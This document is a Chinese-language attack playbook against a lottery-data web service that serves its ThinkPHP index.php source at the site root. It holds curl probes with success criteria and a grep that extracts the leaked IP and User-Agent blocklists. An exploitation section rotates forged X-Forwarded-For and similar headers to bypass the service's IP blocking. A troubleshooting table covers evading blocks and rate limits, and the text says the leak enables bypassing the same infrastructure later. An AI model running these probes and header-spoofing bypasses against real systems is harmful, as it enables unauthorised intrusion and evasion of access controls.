# 站点根路径直出 ThinkPHP index.php 明文源码（含 IP/UA 封锁逻辑 + real_ip 信任 XFF）

## 0. 判定与前置
- 目标形态：多品牌共用一套「开奖数据」服务，前端各品牌 StaticWebsite.js 里 Home_Live 均指向同一个 `https://<域>:<端口>/data/`。
- 漏洞点：该服务**站点根路径 GET /** 被 nginx 当成静态文件下发了 `index.php` 原文。
- 无凭据、无 Cookie；UA 用常规浏览器即可（其反侦察黑名单只挡特定 UA/IP）。

## 1. 探根（主判据）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
curl -sk -m 20 -A "$UA" "https://kj9.target78.example.com:8443/" -D root.hdr -o root.body
head -20 root.hdr
head -5 root.body
```
期望回显：
```
HTTP/2 200
content-type: application/octet-stream
content-length: 4682
last-modified: Sat, 26 Mar 2022 18:35:12 GMT
etag: "623f5ce0-124a"
server: WAF+
- body -
<?php
// +-
// | ThinkPHP [ WE CAN DO IT JUST THINK ]
```

判据三条同时满足才算成立：
1. `content-type: application/octet-stream`（不是 text/html）；
2. body 以 `<?php` 开头；
3. body 里出现 `$iptables` / `real_ip(` 等 PHP 源码片段。

## 2. 抠出反侦察实现
```bash
grep -nE '\$iptables|\$iprows|ip2long|real_ip|HTTP_X_FORWARDED_FOR|HTTP_CLIENT_IP|CF-Connecting-IP|HTTP_X_REAL_IP|preg_match|exit\(' root.body
```
典型原文结构（示例，实际区间以落盘 body 为准）：

```php
<?php
// | ThinkPHP [ WE CAN DO IT JUST THINK ]
// 硬编码 IP 黑名单：ip2long 区间比对，命中直接打发
$iptables = '977012992~977013247|977084416~977084927|1743654912~1743655935|…|3029946827';
// 47 段区间，用 '|' 分隔
foreach (explode('|', $iprows) as $row) {
 // 若 $remoteiplong 落在区间内 → exit('360。！')
}

// UA / Header 指纹封锁
if (preg_match("/manager/", strtolower($_SERVER['HTTP_USER_AGENT']))
 || preg_match("/Alibaba.Security.Heimdall/", $_SERVER['HTTP_USER_AGENT'])
 || 空 UA
 || 特定 iPhone OS / Android 组合
 || 存在 ASPSESSIONIDQASBQDRC Cookie) {
 // exit('360。！')
}

// 客户端 IP 取值：无条件信任代理头（缺陷点）
function real_ip {
 $ip = $_SERVER['REMOTE_ADDR'];
 if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) { /* 取第一个公网 IP，break */ }
 if (isset($_SERVER['HTTP_X_CLIENT_IP'])) { /* 同上 */ }
 if (isset($_SERVER['HTTP_CF_CONNECTING_IP'])){ /* 同上 */ }
 if (isset($_SERVER['HTTP_X_REAL_IP'])) { /* 同上 */ }
 return $ip;
}
```

## 3. 对照实验（证明不是整站无鉴权）
```bash
curl -sk -o /dev/null -w '%{http_code}\n' -A "$UA" "https://kj9.target78.example.com:8443/data/"
# → 403 (nginx)
```
业务数据目录正常 403，只有站点根错配 → 定性为「根路径静态映射错误」，不是目录穿越、不是整站目录列表。

## 4. 利用：伪造 XFF 绕过其 IP 封锁
黑名单比对的是 `real_ip` 的返回值，而 `real_ip` 优先取 XFF 第一个公网 IP；因此把自己的出口伪装成非黑名单 IP 即可：
```bash
# 逐次轮换伪造 IP，避免自身被封
for ip in 203.0.113.7 198.51.100.42 192.0.2.55; do
 curl -sk -m 20 -A "$UA" -H "X-Forwarded-For: $ip" "https://kj9.target78.example.com:8443/data/..." -o resp.txt -w "$ip -> %{http_code} %{size_download}\n"
 sleep 3
done
```
同法可换 `X-Client-IP` / `CF-Connecting-IP` / `X-Real-IP`；XFF 可写多段 `203.0.113.148, 203.0.113.149`，服务端取第一段。

## 5. 附带暴露
- 全站 CORS `*`（`Access-Control-Allow-Origin: *`、`Access-Control-Allow-Methods/Headers` 全开）→ 任意页面可跨域读该服务返回。
- `server: WAF+` 为其自有/定制 WAF 标识，可与上面对照判断是否打到了源站。
- 源码泄露本身给出完整的抗封策略画像：命中即知该运营方会按 UA 指纹 + IP 区间 + 空 UA + 特定 Cookie 拦截侦察流量，后续打同套基础设施时直接绕。

## 6. 失败排查
| 现象 | 原因 | 处置 |
|-|-|-|
| body 是「360。！」或极短提示 | 触发其 UA/IP 黑名单 | 换 Chrome UA；加 XFF 伪造公网 IP |
| 200 但 text/html | 根路径已改回正常 vhost | 错配已修复，转查 /data/ 与前端 JS 里的下一跳 |
| 403/404 | 打到了 CDN 边缘或路径不对 | 端口/SNI/Host 对齐源站再试 |
| 连接重置 | 触发其 CC 封禁 | 单线程、间隔 ≥3s、换出口 |

## 7. 原始证据（本次验证）
- 头：`/opt/artex`
- 体：`/opt/artex`（4682B，含 47 段 IP 黑名单全文）
